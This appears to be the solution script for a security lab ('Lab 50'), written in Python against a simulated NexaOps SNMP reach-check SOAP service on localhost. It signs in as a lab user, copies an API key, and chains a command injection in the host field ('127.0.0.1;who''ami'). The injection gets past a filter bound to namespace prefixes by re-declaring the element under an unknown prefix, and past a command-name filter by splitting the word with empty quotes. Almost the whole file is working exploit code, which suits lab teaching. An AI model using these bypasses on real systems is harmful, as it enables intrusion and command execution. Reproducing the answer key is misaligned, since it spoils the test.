#!/usr/bin/env python3
"""Lab 50 solution: an SNMP reach check behind prefix-bound rules.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, lists the SNMP targets, shows that the SOAP rule
set refuses a separator in <t:host>, then sends the same host element under a namespace prefix the rule set does
not know. The SNMP agent refuses whole command names, so the command is split with an empty quote pair:
127.0.0.1;who''ami. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
NS = "urn:nexaops:agent:snmpreach:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
WSU = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd"
USER = "marcus.chen"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def soap(base: str, key: str, operation: str, body: str):
    """Call SnmpReach with a WS-Security UsernameToken. Returns (reply element, None) or (None, fault text)."""
    envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}" xmlns:wsu="{WSU}">'
                f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{USER}</wsse:Username>"
                f'<wsse:Password Type="PasswordText">{key}</wsse:Password></wsse:UsernameToken></wsse:Security>'
                f"</soapenv:Header><soapenv:Body>{body}</soapenv:Body></soapenv:Envelope>")
    request = urllib.request.Request(f"{base}/soap/SnmpReach", data=envelope.encode(), method="POST",
                                     headers={"Content-Type": "text/xml; charset=utf-8",
                                              "SOAPAction": f'"{NS}/{operation}"'})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            data = response.read()
    except urllib.error.HTTPError as exc:
        data = exc.read()
    root = ET.fromstring(data)
    fault = root.find(f".//{{{SOAP11}}}Fault")
    if fault is not None:
        text = fault.findtext("faultstring") or ""
        detail = fault.findtext("detail/message")
        return None, f"{text} {detail}" if detail else text
    return root.find(f".//{{{NS}}}{operation}Response"), None


def check(base: str, key: str, host_element: str):
    return soap(base, key, "CheckReach",
                f"<t:CheckReach>{host_element}<t:community>nexaops-ro</t:community></t:CheckReach>")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, USER)
    print(f"[+] API key of {USER} copied from My account")

    # 1. The targets the SNMP agent polls, and a normal reach check.
    reply, fault = soap(base, key, "ListTargets", "<t:ListTargets/>")
    if fault:
        fail(f"ListTargets refused: {fault}")
    targets = [item.findtext("host") for item in reply.find("targets")]
    print(f"[+] {reply.findtext('agent')} polls {', '.join(targets)}")
    reply, fault = check(base, key, "<t:host>127.0.0.1</t:host>")
    if fault:
        fail(f"a plain reach check was refused: {fault}")
    print(f"[+] CheckReach 127.0.0.1: reachable={reply.findtext('reachable')}")

    # 2. The rule set screens <t:host> (and <tns:host>) for shell characters...
    _, fault = check(base, key, "<t:host>127.0.0.1;id</t:host>")
    print(f"[+] <t:host>127.0.0.1;id</t:host>: {fault}")

    # 3. ...but a prefix is only a name: <x:host> in the same namespace is the same element to the service.
    prefixed = f'<x:host xmlns:x="{NS}">{{}}</x:host>'
    _, fault = check(base, key, prefixed.format("127.0.0.1;whoami"))
    print(f"[+] <x:host>127.0.0.1;whoami</x:host>: {fault or 'accepted'}")

    # 4. The SNMP agent itself refuses whole command names: an empty quote pair splits the word for it, not for ash.
    host = "127.0.0.1;who''ami"
    reply, fault = check(base, key, prefixed.format(escape(host)))
    if fault:
        fail(f"{host} refused: {fault}")
    output = [item.text or "" for item in reply.find("output")]
    user = output[-1].strip() if output else ""
    if not user or " " in user:
        fail(f"no command output: {output}")
    print(f"[+] whoami on {reply.findtext('agent')}: {user}")


if __name__ == "__main__":
    main()
